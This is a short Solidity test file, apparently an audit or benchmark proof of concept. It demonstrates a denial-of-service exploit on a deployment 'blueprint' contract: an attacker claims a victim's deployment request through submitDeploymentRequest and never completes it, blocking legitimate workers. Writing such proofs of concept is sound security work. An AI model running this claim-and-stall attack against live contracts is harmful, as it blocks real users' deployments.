// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L00_r1 is ExhibitHarness {
    address constant VICTIM = address(0xCAFE);
    address constant WORKER_A = address(0xA11CE1);
    address constant WORKER_B = address(0xA11CE2);
    address constant ATTACKER = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes32 p0 = bytes32(0x1001);
        bytes32 p1 = bytes32(0x1002);

        vm.startPrank(VICTIM);
        bytes32 r0 = blueprint.createProjectIDAndDeploymentRequest(p0, "proposal-zero", "https://app.crestal.network");
        bytes32 r1 = blueprint.createProjectIDAndDeploymentRequest(p1, "proposal-one", "https://app.crestal.network");
        vm.stopPrank();

        // Probe before: a legitimate worker picks up request r0 (succeeds).
        vm.prank(WORKER_A);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p0, r0)
        );
        assertTrue(okBefore, "legit pickup before attack should succeed");

        // Attack: malicious worker grabs r1 and never submits proof.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(p1, r1);

        // Probe after: a fresh legitimate worker cannot pick up r1 anymore.
        vm.prank(WORKER_B);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, r1)
        );
        assertFalse(okAfter, "fresh legit pickup should be blocked by attacker");
    }
}
